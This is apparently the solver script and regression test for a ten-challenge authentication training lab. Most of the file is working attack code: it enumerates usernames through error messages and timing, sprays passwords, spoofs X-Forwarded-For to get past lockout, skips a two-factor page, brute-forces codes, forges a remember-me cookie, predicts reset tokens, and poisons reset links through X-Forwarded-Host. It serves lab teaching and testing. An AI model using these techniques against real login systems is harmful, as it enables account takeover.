#!/usr/bin/env python3
"""Solves every challenge of the authentication lab the intended way, over HTTP only.

    python3 labs/authentication/tests/solve.py              # all ten
    python3 labs/authentication/tests/solve.py safe office  # only these

It is the lab's regression test and, read top to bottom, a compact walkthrough. Spoilers.
"""
import base64
import datetime
import email.utils
import hashlib
import os
import re
import secrets
import statistics
import sys
import time

HERE = os.path.dirname(os.path.abspath(__file__))
sys.path.insert(0, os.path.join(HERE, "..", "..", "..", "tests"))
from labkit import Client, FLAG_RE  # noqa: E402

LAB = "authentication"
APP = os.environ.get("AUTH_APP_URL", "http://127.0.0.1:8220")
EXPLOIT = os.environ.get("AUTH_EXPLOIT_URL", "http://localhost:8221")
URLS = [APP, EXPLOIT]

PASSWORDS = open(os.path.join(HERE, "..", "wordlists", "passwords.txt")).read().split()


def need(condition, message):
    if not condition:
        raise AssertionError(message)


def first_names():
    """The team page gives the names. Staff sign in with their first name."""
    page = Client(APP).get("/team").text
    return [name.split()[0].lower() for name in re.findall(r"<tr><td>([^<]+)</td>", page)]


def login(client, door, username, password, **more):
    return client.post("/door/%s/login" % door, dict({"username": username, "password": password}, **more.pop("data", {})), **more)


def inside(client, door):
    reply = client.get("/door/%s/inside" % door)
    found = set(FLAG_RE.findall(reply.text))
    need(reply.url.endswith("/inside") and len(found) == 1, "%s: no flag inside (ended on %s)" % (door, reply.url))
    return found.pop()


# 1 ---------------------------------------------------------------------------------------
def wifi():
    """The controller still has the factory account from its quick start guide."""
    manual = Client(APP).get("/door/wifi/manual").text
    user = re.search(r"user name\s+(\S+)", manual).group(1)
    password = re.search(r"password\s+(\S+)", manual).group(1)
    web = Client(APP)
    login(web, "wifi", user, password)
    return inside(web, "wifi")


# 2 ---------------------------------------------------------------------------------------
def rota():
    """The error says whether the username exists. Then a hundred common passwords."""
    web = Client(APP)
    existing = [name for name in first_names() if "That is not the password" in login(web, "rota", name, "x").text]
    need(len(existing) == 5 and "gideon" in existing, "five of the team should have a rota account, found %s" % existing)
    for name in existing:
        for password in PASSWORDS:
            if login(web, "rota", name, password).url.endswith("/inside"):
                return inside(web, "rota")
    raise AssertionError("no rota password was in the list")


# 3 ---------------------------------------------------------------------------------------
def housekeeping():
    """Same message for everything, but checking a real account's password takes longer."""
    web = Client(APP)

    def seconds(name):
        return statistics.median(login(web, "housekeeping", name, "x").seconds for _ in range(3))

    # No fixed threshold: how long an answer takes depends on the machine and on how Docker
    # forwards the port. The answers fall in two groups, and the widest gap is between them.
    took = {name: seconds(name) for name in ["zzz-nobody"] + first_names()}
    ordered = sorted(took.values())
    gap, line = max((later - sooner, (later + sooner) / 2) for sooner, later in zip(ordered, ordered[1:]))
    need(gap > 0.012, "real accounts should answer clearly later than the rest (the widest gap is %.0f ms)" % (gap * 1000))
    slow = [name for name in first_names() if took[name] > line]
    need(took["zzz-nobody"] < line and sorted(slow) == ["delphine", "ines", "marisol"], "the slow answers should be the three real accounts, got %s" % slow)
    for name in sorted(slow, key=lambda n: n != "marisol"):       # any order works: this one is quicker
        for password in PASSWORDS:
            if login(web, "housekeeping", name, password).url.endswith("/inside"):
                return inside(web, "housekeeping")
    raise AssertionError("no housekeeping password was in the list")


# 4 ---------------------------------------------------------------------------------------
def cellar():
    """Three strikes per address, and the address is whatever X-Forwarded-For says."""
    mine = "172.31.%d.%d" % (secrets.randbelow(250), secrets.randbelow(250))
    web = Client(APP)
    for _ in range(3):
        need(login(web, "cellar", "sommelier", "x", headers={"X-Forwarded-For": mine}).status == 401, "the first three should just be wrong")
    need(login(web, "cellar", "sommelier", "x", headers={"X-Forwarded-For": mine}).status == 429, "the fourth should be locked out")
    for number, password in enumerate(PASSWORDS):
        address = "10.%d.%d.%d" % (secrets.randbelow(250), number // 250, number % 250)
        if login(web, "cellar", "sommelier", password, headers={"X-Forwarded-For": address}).url.endswith("/inside"):
            return inside(web, "cellar")
    raise AssertionError("the sommelier's password was not in the list")


# 5 ---------------------------------------------------------------------------------------
def frontdesk():
    """The session exists from the moment the password is right. The code page is only a page."""
    web = Client(APP)
    need(login(web, "frontdesk", "porter", "midnight-oil").url.endswith("/code"), "the front desk should ask for a code")
    return inside(web, "frontdesk")


# 6 ---------------------------------------------------------------------------------------
def safe():
    """No limit on guesses, and the form takes a list of codes: send all ten thousand at once."""
    web = Client(APP)
    need(login(web, "safe", "duty-manager", "anchor-chain").url.endswith("/code"), "the safe room should ask for a code")
    need(web.get("/door/safe/inside").url.endswith("/code"), "the safe room should not open before the code")
    need(web.post("/door/safe/code", {"code[]": "abcd"}).status == 401, "a wrong code should be refused")
    reply = web.request("POST", "/door/safe/code", json_body={"code": ["%04d" % n for n in range(10000)]})
    need(reply.url.endswith("/inside"), "one of ten thousand codes should have been right")
    return inside(web, "safe")


# 7 ---------------------------------------------------------------------------------------
def lounge():
    """The stay-signed-in cookie is base64(name).md5(name:joined), and the board says when everyone joined."""
    me, password = "solver_" + secrets.token_hex(4), secrets.token_hex(6)
    web = Client(APP)
    web.post("/door/lounge/register", {"username": me, "password": password})
    login(web, "lounge", me, password, data={"stay": "1"})
    cookie = next(c.value for c in web.jar if c.name == "lounge_stay").replace("%3D", "=")
    today = datetime.date.today()
    days = [(today + datetime.timedelta(days=d)).isoformat() for d in (0, -1, 1)]
    recipe = [d for d in days if cookie == base64.b64encode(me.encode()).decode() + "." + hashlib.md5(("%s:%s" % (me, d)).encode()).hexdigest()]
    need(recipe, "the cookie should be base64(name).md5(name:joined)")
    board = Client(APP).get("/door/lounge/members").text
    since = re.search(r"<td>commodore</td><td>([0-9-]+)</td>", board).group(1)
    forged = base64.b64encode(b"commodore").decode() + "." + hashlib.md5(("commodore:" + since).encode()).hexdigest()
    return inside_with_cookie("lounge", "lounge_stay=" + forged)


def inside_with_cookie(door, cookie):
    reply = Client(APP).get("/door/%s/inside" % door, headers={"Cookie": cookie})
    found = set(FLAG_RE.findall(reply.text))
    need(len(found) == 1, "%s: the forged cookie did not open the door" % door)
    return found.pop()


# 8 ---------------------------------------------------------------------------------------
def server_second(reply):
    """The second the server answered at, by its own clock (the Date header). The lab runs in a
    container and this test on the host: their clocks agree most days, and not after every nap."""
    return int(email.utils.parsedate_to_datetime(reply.headers["Date"]).timestamp())


def bookings():
    """The reset token is md5(username + unix time). Ask for the desk's, note the second, compute it."""
    me, password = "solver_" + secrets.token_hex(4), secrets.token_hex(6)
    web = Client(APP)
    web.post("/door/bookings/register", {"username": me, "password": password})
    asked = server_second(web.post("/door/bookings/forgot", {"username": me}))
    mine = re.search(r"reset\?token=([0-9a-f]{32})", web.get("/door/bookings/mail").text).group(1)
    need(any(hashlib.md5((me + str(t)).encode()).hexdigest() == mine for t in range(asked - 3, asked + 4)), "my own token should be md5(username + time)")
    guest = Client(APP)
    asked = server_second(guest.post("/door/bookings/forgot", {"username": "reservations"}))
    for t in range(asked - 3, asked + 4):
        token = hashlib.md5(("reservations" + str(t)).encode()).hexdigest()
        if guest.get("/door/bookings/reset", {"token": token}).status == 200:
            guest.post("/door/bookings/reset", {"token": token, "password": password})
            login(guest, "bookings", "reservations", password)
            return inside(guest, "bookings")
    raise AssertionError("none of the tokens around that second was accepted")


# 9 ---------------------------------------------------------------------------------------
def payroll():
    """The reset link is built from X-Forwarded-Host, and the mail gateway opens it: the token comes to us."""
    server = Client(EXPLOIT)
    server.post("/_/clear", headers={"Accept": "application/json"})
    web = Client(APP)
    web.post("/door/payroll/forgot", {"username": "bursar"}, headers={"X-Forwarded-Host": EXPLOIT.split("//")[1]})
    token = None
    for hit in server.get("/_/state.json").json()["hits"]:
        found = re.search(r"/door/payroll/reset\?token=([0-9a-f]{32})", hit["uri"])
        token = found.group(1) if found else token
    server.post("/_/clear", headers={"Accept": "application/json"})
    need(token, "the mail gateway never opened the poisoned link")
    password = secrets.token_hex(6)
    web.post("/door/payroll/reset", {"token": token, "password": password})
    login(web, "payroll", "bursar", password)
    return inside(web, "payroll")


# 10 --------------------------------------------------------------------------------------
def office():
    """Answer your own security question, then tell the last step that the password is somebody else's."""
    me, password = "solver_" + secrets.token_hex(4), secrets.token_hex(6)
    web = Client(APP)
    web.post("/door/office/register", {"username": me, "password": password, "question": "pet", "answer": "biscuit"})
    need("There is no account" in web.post("/door/office/forgot", {"username": "leonora"}).text, "the first step should say which usernames exist")
    need(web.post("/door/office/forgot", {"username": "leonora.vance"}).url.endswith("/question"), "the manager's username is the first part of her email")
    need(web.get("/door/office/newpass").url.endswith("/forgot") or web.get("/door/office/newpass").url.endswith("/question") or
         "step 3" not in web.get("/door/office/newpass").text, "step three should not open before the question is answered")
    web.post("/door/office/forgot", {"username": me})
    need(web.post("/door/office/question", {"answer": "biscuit"}).url.endswith("/newpass"), "my own answer should pass step two")
    web.post("/door/office/newpass", {"username": "leonora.vance", "password": password})
    login(web, "office", "leonora.vance", password)
    return inside(web, "office")


CHALLENGES = [
    ("wifi", wifi), ("rota", rota), ("housekeeping", housekeeping), ("cellar", cellar), ("frontdesk", frontdesk),
    ("safe", safe), ("lounge", lounge), ("bookings", bookings), ("payroll", payroll), ("office", office),
]


# What must NOT work: a way into one system must not open another.
def isolation():
    problems = []
    doors = [slug for slug, _ in CHALLENGES]
    known = [("installer", "halyard-setup"), ("gideon", "thunder"), ("marisol", "ginger"), ("sommelier", "matrix"),
             ("porter", "midnight-oil"), ("duty-manager", "anchor-chain")]
    owner = {"installer": "wifi", "gideon": "rota", "marisol": "housekeeping", "sommelier": "cellar", "porter": "frontdesk", "duty-manager": "safe"}
    for username, password in known:
        for door in doors:
            if door == owner[username] or door == "cellar":
                continue
            if login(Client(APP), door, username, password).status != 401:
                problems.append("%s's password also works at the %s door" % (username, door))
    for door in doors:
        reply = Client(APP).get("/door/%s/inside" % door)
        if FLAG_RE.search(reply.text) or not reply.url.endswith("/door/" + door):
            problems.append("the %s door opens without signing in" % door)
    porter = Client(APP)
    login(porter, "frontdesk", "porter", "midnight-oil")
    token = next(c.value for c in porter.jar if c.name == "fm_frontdesk")
    for door in doors:
        if door != "frontdesk" and FLAG_RE.search(Client(APP).get("/door/%s/inside" % door, headers={"Cookie": "fm_%s=%s" % (door, token)}).text):
            problems.append("the front desk session opens the %s door" % door)
    if FLAG_RE.search(Client(APP).get("/door/lounge/inside", headers={"Cookie": "lounge_stay=" + base64.b64encode(b"commodore").decode() + ".x"}).text):
        problems.append("the lounge accepts a stay cookie with a wrong check value")
    if Client(APP).post("/door/office/newpass", {"username": "leonora.vance", "password": "whatever1"}).url.endswith("/office"):
        problems.append("the office lets anyone set a password without a ticket")
    return problems


def solve_all(only=None):
    """Returns (challenge, flag, seconds, error) rows, plus one row per isolation problem."""
    results = []
    for slug, solver in CHALLENGES:
        if only and slug not in only:
            continue
        started = time.monotonic()
        try:
            flag = solver()
            error = None if flag and FLAG_RE.fullmatch(flag) else "no flag came back"
        except Exception as problem:  # noqa: BLE001
            flag, error = None, "%s: %s" % (type(problem).__name__, problem)
        results.append((slug, flag, time.monotonic() - started, error))
    if not only:
        try:
            problems = isolation()
        except Exception as problem:  # noqa: BLE001
            problems = ["%s: %s" % (type(problem).__name__, problem)]
        results += [("isolation", None, 0.0, problem) for problem in problems]
    return results


if __name__ == "__main__":
    failed = 0
    for slug, flag, seconds, error in solve_all(set(sys.argv[1:])):
        if error:
            failed += 1
        print("%-4s %-14s %5.1fs  %s" % ("FAIL" if error else "ok", slug, seconds, error or flag or ""))
    sys.exit(1 if failed else 0)
